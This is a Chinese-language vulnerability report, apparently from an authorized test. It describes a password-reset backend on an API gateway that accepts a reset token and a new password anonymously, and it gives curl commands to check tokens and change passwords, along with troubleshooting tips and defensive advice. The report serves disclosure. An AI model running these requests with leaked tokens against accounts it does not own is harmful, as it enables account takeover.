# IOL gateway-api /v2/Password/reset：重置后端匿名直连可完成改密

## 结论
口令重置的**后端**不在只能经 Next.js server action 调用的位置，而是直接暴露在公网网关：

- `GET  https://<GATEWAY>/v2/Password/reset?hash=<token>` → 校验 token，回显绑定邮箱
- `POST https://<GATEWAY>/v2/Password/reset  {"hash":"<token>","password":"<new>"}` → **HTTP 204，口令真实被改**

全程无需会话、Cookie、Authorization、CSRF token、第二因子。
前端 Next.js server action 对真/假 hash 一律 500 且 digest 相同，属于不可观测层，**不要用它判断 token 有效性**。

token 形态：64 位大写 hex，一次性，绑定邮箱（重放/随机 token 均 404 `Hash inválido.`）。
因此"无 token 接管"不成立；风险在于重置链存在一条脱离应用 UI 的直连通道，
任何泄露的重置链接 / 邮件日志 / Referer / 浏览器历史中的 token 都可被立即离线换口令，
且该链路无 captcha、无二次验证。

## 前置条件
- 一枚由目标 app 的忘记密码流程触发、发送到**自有邮箱**的真实 reset token（64 位大写 hex）。
- 无需登录、无需 Cookie/CSRF/Authorization。
- 能访问 gateway-api 主机；本机挂代理时必须 `--noproxy '*'`。
- 只对授权范围内的自建账号操作。

## 复现

### 1) 校验 token + 回显绑定邮箱（不消费）
```bash
curl -sk --noproxy '*' -i "https://<GATEWAY>/v2/Password/reset?hash=<64HEX>"
```
```http
HTTP/1.1 200 OK
Content-Type: application/json

{"response":{"username":"<绑定邮箱>"},"status":200,"messages":["Success"]}
```

### 2) 门一：GET 不消费 token
同一 token 再 GET 一次 → 200 且结构一致。
（说明可以先用 GET 做 token 有效性/归属侦察，再决定是否改密。）

### 3) 阴性对照
```bash
H=$(openssl rand -hex 32 | tr 'a-f' 'A-F')
curl -sk --noproxy '*' -i "https://<GATEWAY>/v2/Password/reset?hash=$H"
```
```http
HTTP/1.1 404 Not Found

{"response":null,"status":404,"messages":["Hash inválido."]}
```
真/假 token 响应可区分，排除"端点统一返回"。

### 4) 匿名直连完成改密
```bash
curl -sk --noproxy '*' -i -X POST "https://<GATEWAY>/v2/Password/reset" \
  -H 'Content-Type: application/json' \
  -d '{"hash":"<64HEX>","password":"<新口令>"}'
```
判据：`HTTP/1.1 204 No Content`，0 字节 = 改密成功。

### 5) 证明 token 一次性
重置后再次 GET 或重放同一 POST → `404 {"status":404,"messages":["Hash inválido."]}`。

## 判据小结
成立需同时满足：
1. 真 token GET 200 并回显绑定邮箱；随机 token 404；
2. 同一 token GET 两次都不失效；
3. POST `{hash,password}` 无任何会话/CSRF 头返回 204；
4. 重置后同 token 404。

## 失败时的常见原因
| 现象 | 原因 / 处置 |
|---|---|
| 404 `Hash inválido.` | token 已消费/过期/复制截断；重新走忘记密码取新 token |
| 400 | body 非 JSON，或字段名不是 `hash`/`password` |
| 302 / HTML 页面 | 打到了前端 app 域名而非 gateway-api；重置链后端在 API 网关子域 |
| 真 token 也 404 | 该环境已补二次校验（如要求验证码/会话）；换目标或记 negative |
| 假 200 / 假 404 | 本机代理/fake-ip，加 `--noproxy '*'` 复核 |
| Next server action 一律 500 | 正常现象，该层同 digest 不可判；直接打后端 API |

## 影响
- 持任意泄露的 reset token 即可在不接触应用 UI 的情况下完成改密（无 captcha、无二次验证）。
- 若 token 出现在邮件网关日志、监控、Referer、共享收件箱，等效于口令可被第三方改掉。
- 防守建议：重置确认接口绑定会话/一次性短 TTL、限制来源与频率，且不应在前端不可观测的情况下把后端接口裸暴露。